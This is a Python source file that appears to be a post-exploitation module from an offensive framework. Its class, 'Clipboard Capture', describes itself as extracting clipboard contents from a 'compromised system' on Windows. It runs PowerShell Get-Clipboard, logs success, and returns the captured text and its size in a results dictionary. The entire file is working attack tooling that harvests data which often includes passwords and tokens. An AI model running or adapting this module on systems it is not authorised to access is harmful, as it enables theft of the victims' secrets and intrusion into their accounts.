import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class Clipboard:
    def __init__(self, logger=None):
        self.name = "Clipboard Capture"
        self.description = "Extract clipboard contents from compromised system"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def capture(self) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log("Capturing clipboard contents", LogLevel.WARNING, indent=1)
            
            clipboard_data = self._capture_clipboard()
            
            if clipboard_data:
                results["status"] = "successful"
                results["details"]["data_captured"] = True
                results["details"]["content"] = clipboard_data
                results["details"]["content_size"] = len(clipboard_data)
                
                if self.logger:
                    self.logger.log(f"Clipboard captured: {len(clipboard_data)} bytes", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Clipboard empty or access denied"
                if self.logger:
                    self.logger.log("Clipboard empty or access denied", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _capture_clipboard(self) -> Optional[str]:
        try:
            result = subprocess.run(
                ["powershell", "-Command", "Get-Clipboard"],
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                clipboard_content = result.stdout.decode().strip()
                return clipboard_content if clipboard_content else None
            
            return None
        except:
            return None

post_module = Clipboard()
